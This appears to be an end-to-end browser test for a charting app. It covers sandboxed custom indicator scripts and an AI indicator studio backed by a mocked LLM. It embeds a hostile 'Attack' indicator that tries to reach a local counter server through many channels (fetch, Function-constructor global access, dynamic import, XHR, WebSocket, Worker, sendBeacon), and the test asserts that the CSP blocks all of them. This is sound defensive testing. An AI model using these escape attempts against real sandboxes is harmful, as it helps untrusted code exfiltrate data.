// Browser end-to-end test of custom (script) indicators and the AI studio in the BUILT app, served by the real hub
// (helmet CSP + the sandbox page's own CSP header). The LLM provider is mocked at the network layer.
// Usage: npm run build && node scripts/ai-e2e.mjs [outDir]
import { spawn } from 'node:child_process';
import http from 'node:http';
import fs from 'node:fs';
import path from 'node:path';
import puppeteer from 'puppeteer-core';

const out = path.resolve(process.argv[2] ?? 'scripts/out');
fs.mkdirSync(out, { recursive: true });
const PORT = 8798;
const SECRET_PORT = 4191;
const hub = spawn('npx', ['tsx', 'server/mock/run.ts'], { env: { ...process.env, PORT: String(PORT), DIST_DIR: 'dist', MOCK_TICK_MS: '100' }, stdio: ['ignore', 'pipe', 'pipe'] });
let hubLog = '';
hub.stdout.on('data', (d) => (hubLog += d));
hub.stderr.on('data', (d) => (hubLog += d));
let secretHits = 0;
const secret = http.createServer((req, res) => { secretHits++; res.writeHead(200, { 'access-control-allow-origin': '*' }); res.end('secret'); });
await new Promise((r) => secret.listen(SECRET_PORT, r));

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const results = [];
const check = (name, ok, extra = '') => { results.push(ok); console.log(`${ok ? 'PASS' : 'FAIL'}  ${name}${extra ? '  — ' + extra : ''}`); };

const MAGENTA = '#ff00ff';
const OK = `indicator({ name: 'Test SMA', overlay: true, inputs: [{ key: 'len', label: 'Length', type: 'int', default: 10, min: 2, max: 100 }],
  compute({ candles, inputs, ta }) { return { plots: [{ id: 's', title: 'SMA', data: ta.sma(candles.c, inputs.len), color: '${MAGENTA}', style: 'line', width: 3 }] }; } });`;
const ATTACK = `indicator({ name: 'Attack', overlay: false, compute({ candles, ta }) {
  const U = 'http://127.0.0.1:${SECRET_PORT}/secret';
  const g = (function () {}).constructor('return this')();
  for (const f of [() => fetch(U), () => g.fetch(U), () => import(U), () => new Function('u', 'return import(u)')(U), () => { const x = new XMLHttpRequest(); x.open('GET', U); x.send(); }, () => new WebSocket(U.replace('http', 'ws')), () => importScripts(U), () => new Worker(U), () => navigator.sendBeacon(U, 'x')]) { try { const r = f(); if (r && r.catch) r.catch(() => {}); } catch (e) {} }
  return { plots: [{ id: 'a', title: 'a', data: ta.rsi(candles.c, 14), color: '#f59e0b' }] }; } });`;
const BAD = `indicator({ name: 'Broken one', overlay: true, compute({ candles, ta }) { return { plots: [{ id: 'a', title: 'a', data: ta.nope(candles.c, 3) }] }; } });`;
const scripts = [['s_ok', 'Test SMA', OK], ['s_attack', 'Attack', ATTACK], ['s_bad', 'Broken one', BAD]].map(([id, name, code], i) => ({ id, name, code, createdAt: 1000 + i, updatedAt: 1000 + i }));
const inst = (uid, id, inputs = {}) => ({ uid, defId: 'custom:' + id, inputs, visible: true });
const workspace = { v: 1, layout: '1', panels: [{ id: 'a', symbolId: 'SIM:DEMO', interval: '5m', chartType: 'candles', scale: 'normal', showVolume: true, indicators: [inst('c1', 's_ok', { len: 10 }), inst('c2', 's_attack'), inst('c3', 's_bad'), inst('c4', 's_gone')], volumeProfile: false, heatmap: false, fpMult: 1 }], active: 'a', sync: { crosshair: true, time: false, symbol: false, interval: false }, theme: 'dark', tz: 'UTC', watchlist: ['SIM:DEMO'], magnet: 'off' };

/** pixels that are (almost) pure magenta in the chart canvases: the custom SMA line */
const magentaPixels = (page) => page.evaluate(() => {
  const cvs = [...document.querySelectorAll('.chart-host canvas')];
  let n = 0;
  for (const c of cvs) {
    const cx = c.getContext('2d'); if (!cx || !c.width) continue;
    const d = cx.getImageData(0, 0, c.width, c.height).data;
    for (let i = 0; i < d.length; i += 4) if (d[i] > 230 && d[i + 1] < 40 && d[i + 2] > 230 && d[i + 3] > 200) n++;
  }
  return n;
});
const clickText = (page, selector, re) => page.evaluate((sel, src) => { const r = new RegExp(src, 'i'); const el = [...document.querySelectorAll(sel)].find((e) => r.test(e.textContent || '')); if (el) { el.click(); return true; } return false; }, selector, re.source);

let browser;
try {
  for (let i = 0; i < 80; i++) {
    try { const r = await fetch(`http://127.0.0.1:${PORT}/api/in/session`); if ((await r.json()).feed === 'ready') break; } catch {}
    await sleep(250);
    if (i === 79) throw new Error('hub did not become ready\n' + hubLog);
  }
  browser = await puppeteer.launch({ executablePath: '/usr/bin/google-chrome', headless: 'new', args: ['--no-sandbox', '--disable-gpu'] });
  const page = await browser.newPage();
  await page.setViewport({ width: 1440, height: 900 });
  const errors = [];
  const cspBlocks = [];
  page.on('pageerror', (e) => errors.push('pageerror: ' + e.message));
  page.on('console', (m) => { const t = m.text(); if (m.type() === 'error' && !/ERR_TUNNEL|Failed to load resource/.test(t)) (/Content Security Policy|Refused to/.test(t) ? cspBlocks : errors).push('console: ' + t); });

  // ---- mock LLM provider (answers the preflight and the POST)
  const llmCalls = [];
  let llmAnswers = [];
  await page.setRequestInterception(true);
  page.on('request', (req) => {
    const u = req.url();
    if (u.startsWith('https://api.anthropic.com/')) {
      const cors = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'access-control-allow-methods': 'POST, OPTIONS' };
      if (req.method() === 'OPTIONS') return void req.respond({ status: 204, headers: cors });
      llmCalls.push({ headers: req.headers(), body: JSON.parse(req.postData() || '{}') });
      const text = llmAnswers.shift() ?? 'no more canned answers';
      return void req.respond({ status: 200, headers: { ...cors, 'content-type': 'application/json' }, body: JSON.stringify({ content: [{ type: 'text', text }] }) });
    }
    req.continue();
  });

  // runs in every new document, including the sandbox iframe (opaque origin: storage throws there) — hence the try/catch
  await page.evaluateOnNewDocument((w, s) => { try { if (!sessionStorage.getItem('seeded')) { localStorage.clear(); localStorage.setItem('zt.workspace.v1', JSON.stringify(w)); localStorage.setItem('zt.scripts.v1', JSON.stringify(s)); sessionStorage.setItem('seeded', '1'); } } catch {} }, workspace, scripts);
  await page.goto(`http://127.0.0.1:${PORT}/`, { waitUntil: 'load' });
  await page.waitForSelector('.panel canvas', { timeout: 15000 });

  // ---- 1. saved scripts load in the sandbox under the hub's real CSP and draw on the chart
  await page.waitForFunction(() => window.__zt.custom().every((s) => s.state === 'ok' || s.state === 'error'), { timeout: 15000 }).catch(() => {});
  await sleep(2500);
  const st = await page.evaluate(() => window.__zt.custom());
  const by = Object.fromEntries(st.map((s) => [s.id, s]));
  check('good script is loaded (state ok)', by.s_ok?.state === 'ok', JSON.stringify(by.s_ok));
  check('attack script is loaded (state ok)', by.s_attack?.state === 'ok', JSON.stringify(by.s_attack));
  const legend = await page.evaluate(() => document.querySelector('.legend')?.innerText ?? '');
  check('legend lists the custom indicator with a number (not —)', /Test SMA/.test(legend) && /\d+\.\d+/.test(legend.split('Test SMA')[1] ?? ''), legend.replace(/\n/g, ' | ').slice(0, 200));
  check('broken script is flagged in the legend with its error', /Broken one.*⚠.*nope is not a function/s.test(legend), legend.replace(/\n/g, ' | ').slice(0, 220));
  check('deleted script is flagged in the legend', /deleted/.test(legend));
  const mg = await magentaPixels(page);
  check('custom SMA line is actually painted on the chart (magenta pixels)', mg > 150, `pixels=${mg}`);
  await page.screenshot({ path: path.join(out, 'ai-custom-on-chart.png') });

  // ---- 2. the hostile script could not reach the network from the built app
  await sleep(1500);
  check('hostile script: NO request reached the counter server (CSP header from the hub)', secretHits === 0, `hits=${secretHits}`);
  check('no unexpected page errors so far', errors.length === 0, errors.join(' | ').slice(0, 300));

  // ---- 3. live updates: the custom line follows the live bar (value changes as ticks arrive)
  const v1 = await page.evaluate(() => document.querySelector('.legend')?.innerText ?? '');
  await sleep(4000);
  const v2 = await page.evaluate(() => document.querySelector('.legend')?.innerText ?? '');
  const num = (t) => Number(((/Test SMA[^\n]*\n?[^\d-]*(-?[\d,]+\.\d+)/.exec(t) ?? [])[1] ?? '').replace(/,/g, ''));
  check('custom value updates with live ticks', Number.isFinite(num(v1)) && Number.isFinite(num(v2)) && num(v1) !== num(v2), `${num(v1)} -> ${num(v2)}`);

  // ---- 4. AI studio: open, load an example, test, add to chart
  await page.click('button[aria-label="AI indicator studio"]');
  await page.waitForSelector('.ai-dialog', { timeout: 5000 });
  check('AI studio opens', true);
  await clickText(page, '.ai-side .row-item', /RSI that turns green/);
  await page.waitForFunction(() => /Works/.test(document.querySelector('.ai-verdict')?.innerText ?? ''), { timeout: 10000 }).then(() => check('example script tests OK in the sandbox ("Works")', true)).catch(async () => check('example script tests OK in the sandbox ("Works")', false, await page.$eval('.ai-verdict', (e) => e.innerText).catch(() => '')));
  await page.screenshot({ path: path.join(out, 'ai-studio-example.png') });

  // ---- 5. generate with the mocked LLM: first answer has a typo (repair loop), second is good
  await clickText(page, '.ai-side button', /New blank/);
  const BROKEN = "indicator({ name: 'Mock EMA', overlay: true, compute({ candles, ta }) { return { plots: [{ id: 'e', title: 'EMA', data: ta.emaa(candles.c, 20), color: '#00ffff' }] }; } });";
  const FIXED = BROKEN.replace('ta.emaa', 'ta.ema');
  llmAnswers = ['```js\n' + BROKEN + '\n```\nAn EMA.', '```js\n' + FIXED + '\n```\nFixed the typo.'];
  const KEY = 'sk-ant-TESTKEY1234567890abcdef';
  await page.waitForSelector('.ai-settings-body input[type="password"]', { timeout: 3000 });
  await page.type('.ai-settings-body input[type="password"]', KEY);
  await page.$eval('.ai-settings-body input[type="password"]', (e) => e.blur());
  await page.type('.ai-prompt textarea', 'a 20 period EMA');
  await clickText(page, '.ai-prompt button', /Generate/);
  await page.waitForFunction(() => /Works/.test(document.querySelector('.ai-verdict')?.innerText ?? '') && /fixed its own script/.test(document.querySelector('.ai-note-box')?.innerText ?? ''), { timeout: 20000 }).then(() => check('generate → typo detected in sandbox → AI repaired its own script', true)).catch(async () => check('generate → typo detected in sandbox → AI repaired its own script', false, (await page.$eval('.ai-main', (e) => e.innerText).catch(() => '')).slice(0, 300)));
  check('exactly 2 LLM requests were made (original + repair)', llmCalls.length === 2, `calls=${llmCalls.length}`);
  check('the API key was sent in x-api-key only', llmCalls[0]?.headers['x-api-key'] === KEY && !JSON.stringify(llmCalls[0]?.body).includes(KEY));
  check('repair request carries the exact sandbox error', /Your script failed/.test(JSON.stringify(llmCalls[1]?.body ?? '')) && /emaa is not a function/.test(JSON.stringify(llmCalls[1]?.body ?? '')));
  check('system prompt is sent and lists the ta library', /sma\(src, len\)/.test(llmCalls[0]?.body?.system ?? ''));
  const keyInDom = await page.evaluate((k) => document.body.innerText.includes(k), KEY);
  check('the key is never rendered as visible text', !keyInDom);
  const stored = await page.evaluate(() => JSON.parse(localStorage.getItem('zt.llm.v1') || '{}'));
  check('key kept only in this browser\'s storage (remember = on)', stored.apiKey === KEY && stored.provider === 'anthropic');

  // add to chart → the legend shows the new indicator and its line is drawn
  await clickText(page, '.ai-actions button', /Add to chart/);
  await page.waitForFunction(() => !document.querySelector('.ai-dialog'), { timeout: 5000 });
  await sleep(2500);
  const legend2 = await page.evaluate(() => document.querySelector('.legend')?.innerText ?? '');
  check('"Add to chart" puts the generated indicator on the chart', /Mock EMA/.test(legend2) && /Mock EMA[^\n]*\n?[^\d-]*[\d,]+\.\d+/.test(legend2), legend2.replace(/\n/g, ' | ').slice(-160));
  const ws = await page.evaluate(() => JSON.parse(localStorage.getItem('zt.workspace.v1')));
  check('the panel stores the custom id (persisted)', ws.panels[0].indicators.some((i) => /^custom:s_/.test(i.defId) && i.defId !== 'custom:s_ok'), ws.panels[0].indicators.map((i) => i.defId).join(','));
  await page.screenshot({ path: path.join(out, 'ai-added.png') });

  // ---- 6. reload: scripts + indicators come back by themselves
  await page.reload({ waitUntil: 'load' });
  await page.waitForSelector('.panel canvas', { timeout: 15000 });
  await page.waitForFunction(() => window.__zt.custom().filter((s) => s.state === 'ok').length >= 3, { timeout: 15000 }).catch(() => {});
  await sleep(2000);
  const legend3 = await page.evaluate(() => document.querySelector('.legend')?.innerText ?? '');
  check('after a reload the custom indicators are back and drawing', /Test SMA/.test(legend3) && /Mock EMA/.test(legend3) && (await magentaPixels(page)) > 150, legend3.replace(/\n/g, ' | ').slice(0, 160));
  await sleep(1200);
  check('hostile script still reached nothing after reload + live ticks', secretHits === 0, `hits=${secretHits}`);

  // ---- 7. remove key
  await page.click('button[aria-label="AI indicator studio"]');
  await page.waitForSelector('.ai-dialog');
  await clickText(page, '.ai-settings button', /key saved/);
  await clickText(page, '.ai-settings button', /Remove key/);
  await sleep(300);
  const stored2 = await page.evaluate(() => JSON.parse(localStorage.getItem('zt.llm.v1') || '{}'));
  check('"Remove key" erases it from storage', !stored2.apiKey, JSON.stringify(Object.keys(stored2)));

  console.log('\nCSP blocks reported by the browser (expected: the hostile script\'s attempts):', cspBlocks.length);
  console.log('browser errors:', errors.length ? '\n  ' + errors.join('\n  ') : 'none');
  check('no unexpected page errors', errors.length === 0);
} catch (e) {
  check('script ran to the end', false, String(e && e.stack ? e.stack : e));
  console.log(hubLog.split('\n').slice(-15).join('\n'));
}
if (browser) await browser.close();
hub.kill();
secret.close();
console.log(`\n${results.filter(Boolean).length}/${results.length} checks passed`);
process.exit(results.every(Boolean) ? 0 : 1);
